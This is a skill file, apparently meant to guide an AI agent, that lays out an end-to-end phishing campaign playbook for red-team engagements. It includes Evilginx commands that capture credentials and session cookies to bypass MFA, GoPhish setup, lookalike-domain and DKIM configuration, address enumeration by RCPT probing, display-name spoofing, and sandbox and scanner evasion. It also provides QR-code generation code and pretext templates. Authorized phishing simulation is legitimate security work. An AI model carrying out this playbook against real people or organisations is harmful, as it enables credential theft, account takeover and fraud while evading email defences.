---
name: offensive-phishing
description: 'Runs authorized phishing campaigns end to end for red-team engagements —
  the full lifecycle from infrastructure to reporting. Covers lookalike-domain acquisition
  and aging, SPF/DKIM/DMARC setup for deliverability, GoPhish campaign management, adversary-in-the-middle
  credential + session-cookie capture with Evilginx (MFA bypass), email-authentication gaps
  (SPF softfail, display-name and homoglyph spoofing), gateway evasion, QR-code phishing
  (quishing), OSINT-driven spear-phishing pretexts, and callback (BazarCall-style) lures.
  Deliverability and MFA-bypass proof are the core discipline, not payload weaponization. Use
  when planning or running an authorized phishing simulation, standing up phishing infrastructure,
  or testing whether MFA survives an AiTM proxy. Activates for GoPhish, Evilginx, phishlet,
  DMARC, dnstwist, homoglyph domain, quishing, spear phishing, and MFA bypass.

  '
domain: cybersecurity
subdomain: social-engineering
tags:
- phishing
- gophish
- evilginx
- AiTM
- MFA-bypass
- DMARC
- homoglyph
- quishing
- dnstwist
- ATT&CK-T1566.002
- ATT&CK-T1111
- ATT&CK-T1204.002
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1566.001
- T1566.002
- T1566.003
- T1204.002
- T1111
related_skills:
- performing-initial-access-with-evilginx3
- offensive-social-engineering
- gophish
- hunt-mfa-bypass
---
# Offensive: Phishing Campaigns

## When to Use

Use this skill to plan and execute an authorized phishing simulation: you are measuring whether
a target organization's people and its email-security stack resist a realistic email-based
social-engineering attack. The deliverable is not "we sent scary emails" — it is per-department
click/submit/report metrics, a demonstrated MFA-bypass (or not), and concrete gateway/DMARC/
training recommendations.

High-value scenarios, in order of what an engagement usually wants:

- **AiTM credential + session capture** (Evilginx) — proves that phishing defeats the target's
  MFA, the single most impactful phishing finding today.
- **Spear phishing of high-value roles** — finance (invoice/BEC), IT/helpdesk, execs — tests a
  motivated adversary, not just baseline awareness.
- **Gateway/DMARC posture** — do softfail SPF, unaligned DMARC, or open redirects let mail
  through? That is a technical finding independent of any click.
- **Quishing and callback lures** — QR codes and phone-callback pretexts route around URL/
  attachment scanners.

**Authorization:** phishing touches real employees. Written scope must name the target list
(no out-of-scope individuals), the vectors permitted, and a blue-team deconfliction contact for
non-blind tests. Never phish outside that list, and store captured credentials encrypted.

## Prerequisites

- A registered **lookalike domain**, aged 2–8 weeks with benign content and low-volume mail.
- **GoPhish** on a VPS with a valid TLS cert; an SMTP relay (reputable provider or self-hosted
  Postfix with DKIM signing).
- **Evilginx** if MFA-bypass / session capture is in scope, plus the relevant phishlet.
- `dnstwist` for domain-permutation candidates; `dig`/`whois` for DNS + reputation checks.
- A test mailbox on the target's mail platform (or your own tenant of the same product) to
  smoke-test rendering and deliverability before launch.

## The Deliverability & Consent Gate (read first — non-negotiable)

**A campaign that lands in quarantine, or a "success" you can't tie to an in-scope target, is
not a finding — a delivered lure with tracked, attributable engagement is.** And every recipient
must be inside the written scope.

**NOT a valid result:**
- A click/submission from an address not on the approved target list — discard it; it may be a
  scanner, a forwarded copy, or an out-of-scope person.
- "The email was sent" with no delivery confirmation — softfail/quarantine means it never
  reached the inbox; report the *gateway* behavior, not a phishing success.
- A cloned login page that collected a password but no session — against MFA that is not access.

**IS a valid result:**
- A delivered lure with GoPhish-tracked open/click/submit tied to an approved recipient.
- Captured **session cookies** (Evilginx) that replay into an authenticated session past MFA —
  demonstrate the replay.
- A demonstrated auth-gap: mail delivered despite SPF softfail / DMARC misalignment, proven by
  headers.

**Discipline:** send every campaign to your own mailbox first; verify rendering, link tracking,
and that it reaches the inbox (not spam) before any target receives it.

## Workflow

### Step 1 — Domain acquisition, aging, and DNS auth
Pick a permutation that survives a glance, then set records so gateways don't reject you:
```bash
dnstwist --registered targetcorp.com          # homoglyph/TLD/hyphen candidates + who's taken
whois targetcorp-portal.com                    # confirm clean history / no reputation flags
```
```text
# TXT records on the phishing domain (deliverability foundation)
targetcorp-portal.com          TXT  "v=spf1 ip4:203.0.113.50 -all"
mail._domainkey.<domain>       TXT  "v=DKIM1; k=rsa; p=<2048-bit pubkey>"
_dmarc.<domain>                TXT  "v=DMARC1; p=none; rua=mailto:dmarc@<domain>"   # p=none during warmup
```
```bash
opendkim-genkey -s mail -d targetcorp-portal.com -b 2048   # generate the DKIM keypair
dig TXT targetcorp-portal.com; dig TXT _dmarc.targetcorp-portal.com   # verify propagation
```

### Step 2 — Stand up GoPhish
```bash
wget https://github.com/gophish/gophish/releases/download/v0.12.1/gophish-v0.12.1-linux-64bit.zip
unzip gophish-v0.12.1-linux-64bit.zip -d /opt/gophish
certbot certonly --standalone -d phish.targetcorp-portal.com   # TLS for the phish + admin servers
# In config.json point admin_server (0.0.0.0:3333) and phish_server (0.0.0.0:443) at the certs
cd /opt/gophish && ./gophish
```
Build the Sending Profile (your relay), the Landing Page (cloned or Evilginx-fronted), the Email
Template, and the Groups (approved targets only). GoPhish tracks opens/clicks/submissions and
captures form posts natively.

### Step 3 — Recipient enumeration and email-format derivation (OSINT)
```bash
theHarvester -d targetcorp.com -b linkedin,bing,crtsh -l 500   # names, some addresses
# Derive the format, then verify which addresses exist:
smtp-user-enum -M RCPT -U emails.txt -t mail.targetcorp.com    # RCPT TO probing
```
Cross-check every derived address against the approved scope list before it enters a Group.

### Step 4 — AiTM credential + session capture with Evilginx
This is the MFA-bypass path: Evilginx reverse-proxies the *real* login portal, so it captures
credentials **and** the post-MFA session cookies.
```bash
# Configure the daemon and a phishlet (e.g. an O365/M365 phishlet)
evilginx> config domain targetcorp-portal.com
evilginx> config ipv4 external 203.0.113.50
evilginx> phishlets hostname o365 login.targetcorp-portal.com
evilginx> phishlets enable o365
evilginx> lures create o365
evilginx> lures get-url 0      # the lure URL to place in the GoPhish template
```
When a target authenticates through the lure, Evilginx logs the username, password, and session
tokens. **Prove the finding by replaying the captured cookies into a fresh browser** and reaching
an authenticated page without an MFA prompt. See performing-initial-access-with-evilginx3 for the
full phishlet workflow.

### Step 5 — Email authentication & spoofing tests (technical findings)
Independent of any click, test whether the gateway enforces what the DNS claims:
```bash
dig TXT targetcorp.com | grep -i spf      # ~all (softfail) is a delivery gap; -all is hardfail
```
- **SPF softfail (`~all`):** send from an unlisted IP; if it lands in the inbox (often tagged
  but delivered), report the gap. Pair with valid DKIM on your own domain for reliability.
- **Display-name spoofing:** `From: "IT Security <security@targetcorp.com>" <you@lookalike>` —
  most clients show the display name and hide the real address.
- **DMARC alignment:** if `p=none` or the org's DMARC isn't enforced, spoofs land. Prove it with
  the received headers.

### Step 6 — Gateway evasion & alternative vectors
When URL/attachment scanning is strict, route around it:
```text
- Redirect chains: benign domain -> 302 -> lure; open redirects on trusted domains (Google/Adobe)
- Time-delayed serving: benign page during sandbox detonation, lure after
- Password-protected / nested archives (password in the email body)
```
Quishing — a QR code embeds the URL in an image, past URL scanners:
```python
import qrcode
qr = qrcode.QRCode(version=1, box_size=10, border=4)
qr.add_data("https://login.targetcorp-portal.com/auth"); qr.make(fit=True)
qr.make_image(fill_color="black", back_color="white").save("mfa_setup_qr.png")
# Pretext: "Scan to complete MFA enrollment."
```
Callback (BazarCall) lures pair an email ("$499 subscription charge — call to cancel") with a
vishing operator; coordinate with offensive-social-engineering.

### Step 7 — Launch, monitor, and evidence
```text
[ ] Send a test to the operator's own mailbox; confirm inbox (not spam) + link tracking works
[ ] Launch in waves (stagger send times) to avoid bulk-submission alerts and rate flags
[ ] Watch the GoPhish dashboard: opens -> clicks -> submissions
[ ] Screenshot every credential/session capture with a timestamp and the recipient
[ ] Stop the campaign at the authorized end time; send no further mail
```

## Pretext & Vector Reference

| Scenario | Pretext | Vector / payload |
|----------|---------|------------------|
| Helpdesk reset | "Compliance password rotation, lockout in 24h" | Evilginx-fronted SSO lure |
| Vendor invoice (BEC) | "Updated banking details for payment" | Attachment or link to portal |
| Document signature | "HR doc awaiting signature" (DocuSign look) | Cloned/AiTM credential page |
| MFA enrollment | "Complete MFA setup" | Quishing QR → Evilginx lure |
| Callback (BazarCall) | "$499 renewal — call to cancel" | Email → vishing handoff |

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from a send log:

1. **What did the attacker achieve?** A delivered, tracked engagement from an approved target,
   or replayed session cookies that reached an authenticated page past MFA. A collected password
   against MFA, without a session, is not access.
2. **What does the org lose?** Account takeover surviving MFA (session theft), a deliverability/
   DMARC gap that lets spoofs into inboxes, or a measured human click-rate by department.
   Quantify it.
3. **In scope and reproducible?** Every recipient on the approved list, the domain/infra still
   live, and a second operator could reproduce the delivery and capture from your steps.

## Key Concepts

| Term | Definition |
|------|-----------|
| **AiTM / Evilginx** | Adversary-in-the-middle reverse proxy that relays the real login and steals the post-MFA session cookie |
| **Phishlet** | Evilginx config describing how to proxy a specific site and which cookies to capture |
| **SPF softfail (`~all`)** | SPF policy that tags but usually still delivers unlisted-IP mail — a deliverability gap |
| **DMARC alignment** | Whether SPF/DKIM identifiers match the From domain and the policy is enforced (`p=reject`) |
| **Quishing** | Phishing via a QR code, which hides the URL from email URL scanners |
| **Homoglyph domain** | Lookalike domain using visually similar characters (rn→m, 0→o) or a TLD swap |

## Tools & Systems

- **GoPhish** — campaign management, template/landing hosting, and open/click/submit tracking.
- **Evilginx** — AiTM reverse proxy for credential + session-cookie capture (MFA bypass).
- **dnstwist** — domain permutation engine for lookalike-domain selection.
- **opendkim / Postfix / dig** — DKIM signing and SPF/DKIM/DMARC setup and verification.
- **theHarvester / smtp-user-enum** — recipient OSINT and address validation (scope-checked).
- **qrcode (Python)** — generate quishing QR images.

## Common Pitfalls

- **Reporting sends as successes.** Softfail/quarantine means it never hit the inbox. Confirm
  delivery to your own test mailbox first, and report gateway behavior honestly.
- **Counting out-of-scope hits.** A click from someone not on the approved list is noise (or a
  scanner) — discard it, don't inflate metrics with it.
- **"Password captured" against MFA.** Without a replayable session cookie, MFA still blocks
  access. The finding is the session replay, not the password.
- **Fresh domain, cold send.** Unaged domains and missing SPF/DKIM/DMARC get you quarantined
  before anyone sees the lure. Age and authenticate first.
- **Big-bang blast.** Bulk sends trip rate limits and SOC bulk-submission alerts — stagger waves.
- **Leaving infra and creds around.** Tear down domains/servers and store captures encrypted;
  clean up is part of the engagement.

## Related Skills & Chains

- **performing-initial-access-with-evilginx3** — the deep phishlet + session-replay workflow this skill hands off to for MFA bypass.
- **gophish** — the campaign-platform tool skill driven throughout for delivery and tracking.
- **offensive-social-engineering** — vishing/callback and physical vectors that pair with email lures (BazarCall handoff).
- **hunt-mfa-bypass** — once you hold a session or creds, hunt for MFA-enrollment and step-up gaps in the app itself.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public
red-team tradecraft (GoPhish, Evilginx) and the email-auth RFCs (RFC 7208 SPF, 6376 DKIM, 7489
DMARC; NIST SP 800-177). Source: github.com/SnailSploit/Claude-Red*
